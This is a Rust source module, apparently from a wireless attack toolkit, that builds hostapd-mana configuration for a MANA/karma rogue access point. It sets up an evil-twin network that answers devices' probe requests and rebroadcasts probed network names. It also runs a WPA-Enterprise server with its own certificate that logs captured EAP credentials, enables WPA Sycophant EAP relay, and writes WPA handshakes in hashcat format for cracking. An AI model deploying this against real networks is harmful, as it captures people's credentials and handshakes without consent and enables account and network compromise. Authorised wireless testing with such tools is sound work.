//! [P4.1] hostapd config generation for the MANA/karma rogue-AP attack.
//! Split out of the former monolithic mana.rs. Shared state, structs and
//! cross-cutting helpers live in the parent module (`use super::*`).

use super::*;

// ==================== Config Generation ====================

pub(super) fn generate_hostapd_config(
    config: &ManaRequest,
    ssid: &str,
    loud_mode: bool,
    ssid_list_path: &str,
) -> String {
    let mut c = String::new();

    // Basic configuration
    c.push_str(&format!("interface={}\n", config.interface));
    c.push_str(&format!("ssid={}\n", ssid));
    c.push_str(&format!("channel={}\n", config.channel));
    c.push_str("driver=nl80211\n");

    // Set BSSID if provided
    if let Some(ref bssid) = config.bssid {
        c.push_str(&format!("bssid={}\n", bssid));
    }

    // Determine if 5GHz
    if config.channel > 14 {
        c.push_str("hw_mode=a\n");
        c.push_str("ieee80211n=1\n");
        c.push_str("ieee80211ac=1\n");
    } else {
        c.push_str("hw_mode=g\n");
        c.push_str("ieee80211n=1\n");
    }

    // Security configuration
    let security = config.security.as_deref().unwrap_or("open").to_lowercase();
    let eap_enabled = config.eap_enabled.unwrap_or(false) || security == "wpa-eap";

    if eap_enabled {
        // WPA-Enterprise (EAP) for credential capture
        let cert_name = config.cert_name.as_deref().unwrap_or("default");
        let cert_dir = crate::web::certs::get_cert_dir(cert_name)
            .unwrap_or_else(|| std::path::PathBuf::from(format!("{}/certs/default", WORK_DIR)));

        c.push_str("\n# WPA-Enterprise (EAP) - Credential Capture Mode\n");
        c.push_str("auth_algs=1\n");
        c.push_str("wpa=2\n");
        c.push_str("wpa_key_mgmt=WPA-EAP\n");
        c.push_str("rsn_pairwise=CCMP\n");
        c.push_str("ieee8021x=1\n");
        c.push_str("\n# EAP server configuration\n");
        c.push_str("eap_server=1\n");
        c.push_str(&format!(
            "eap_user_file={}/eap_users_{}.conf\n",
            WORK_DIR, config.interface
        ));
        c.push_str(&format!("ca_cert={}\n", cert_dir.join("ca.pem").display()));
        c.push_str(&format!(
            "server_cert={}\n",
            cert_dir.join("server.pem").display()
        ));
        c.push_str(&format!(
            "private_key={}\n",
            cert_dir.join("server.key").display()
        ));
        c.push_str("private_key_passwd=\n");
        if cert_dir.join("dh_param.pem").exists() {
            c.push_str(&format!(
                "dh_file={}\n",
                cert_dir.join("dh_param.pem").display()
            ));
        }
        c.push_str(&format!(
            "\n# EAP credential logging\nkarma_eap_cred_file={}/karma_creds_{}.log\n",
            WORK_DIR, config.interface
        ));
    } else {
        match security.as_str() {
            "wep" => {
                c.push_str("\n# WEP Security\n");
                // auth_algs=3 allows both Open System and Shared Key authentication
                c.push_str("auth_algs=3\n");
                c.push_str("wpa=0\n");
                if let Some(ref key) = config.password {
                    let is_hex = key.chars().all(|ch| ch.is_ascii_hexdigit());
                    let len = key.len();
                    if is_hex && (len == 10 || len == 26) {
                        // Hex key — no quotes
                        c.push_str(&format!("wep_key0={}\n", key));
                    } else {
                        // ASCII key — quoted
                        c.push_str(&format!("wep_key0=\"{}\"\n", key));
                    }
                    c.push_str("wep_default_key=0\n");
                }
            }
            "wpa" => {
                c.push_str("\n# WPA Security\n");
                c.push_str("auth_algs=1\n");
                c.push_str("wpa=1\n");
                c.push_str("wpa_key_mgmt=WPA-PSK\n");
                c.push_str("wpa_pairwise=TKIP\n");
                if let Some(ref password) = config.password {
                    c.push_str(&format!("wpa_passphrase={}\n", password));
                }
            }
            "wpa2" => {
                c.push_str("\n# WPA2 Security\n");
                c.push_str("auth_algs=1\n");
                c.push_str("wpa=2\n");
                c.push_str("wpa_key_mgmt=WPA-PSK\n");
                c.push_str("rsn_pairwise=CCMP\n");
                if let Some(ref password) = config.password {
                    c.push_str(&format!("wpa_passphrase={}\n", password));
                }
            }
            "wpa3" => {
                c.push_str("\n# WPA3 Security (SAE)\n");
                c.push_str("auth_algs=1\n");
                c.push_str("wpa=2\n");
                c.push_str("wpa_key_mgmt=SAE\n");
                c.push_str("rsn_pairwise=CCMP\n");
                c.push_str("ieee80211w=2\n");
                c.push_str("sae_pwe=2\n");
                if let Some(ref password) = config.password {
                    c.push_str(&format!("sae_password={}\n", password));
                }
            }
            _ => {
                c.push_str("\n# Open Network\n");
                c.push_str("auth_algs=1\n");
                c.push_str("wpa=0\n");
            }
        }
    }

    // Karma settings
    let karma_enabled = config.karma_enabled.unwrap_or(false);

    c.push_str("\n# Karma Settings\n");
    if karma_enabled {
        c.push_str("karma=1\n");

        if loud_mode {
            c.push_str("karma_loud=1\n");
        } else {
            c.push_str("karma_loud=0\n");
        }

        let interval = config.karma_loud_interval.unwrap_or(500);
        c.push_str(&format!("karma_loud_interval={}\n", interval));

        // SSID list file for broadcasting.
        // Always include when loud mode is on — even if empty initially,
        // the agent will append probed SSIDs dynamically and send
        // KARMA_RELOAD_SSIDS to make hostapd broadcast them.
        if loud_mode
            || config
                .karma_ssid_list
                .as_ref()
                .map_or(false, |l| !l.is_empty())
        {
            c.push_str(&format!("karma_ssid_list_file={}\n", ssid_list_path));
        }
    } else {
        c.push_str("karma=0\n");
    }

    // WPA Sycophant (EAP relay)
    if config.wpa_sycophant.unwrap_or(false) {
        c.push_str("\n# WPA Sycophant (EAP relay)\n");
        c.push_str("mana_eapsuccess=1\n");
        c.push_str("mana_eaptls=1\n");
        c.push_str(&format!("mana_credout={}/mana_creds.txt\n", WORK_DIR));
    }

    // 4-way handshake capture in hashcat-22000 format. The hostapd-mana fork
    // appends one line per M2 received here, which `get_captured_data()` reads
    // back to populate `handshakes_captured`. Harmless for open APs (no M2 →
    // file stays empty). The directive is parsed only by our patched fork
    // (hostap/hostapd/config_file.c → karma_wpaout) — stock hostapd ignores it.
    c.push_str("\n# Karma WPA handshake capture\n");
    c.push_str(&format!("karma_wpaout={}/mana_wpa.hccapx\n", WORK_DIR));

    // Additional settings
    c.push_str("\nwmm_enabled=1\n");
    c.push_str("ignore_broadcast_ssid=0\n");

    // Control interface for socket communication
    c.push_str("\nctrl_interface=/var/run/hostapd\n");
    c.push_str("ctrl_interface_group=0\n");

    c
}
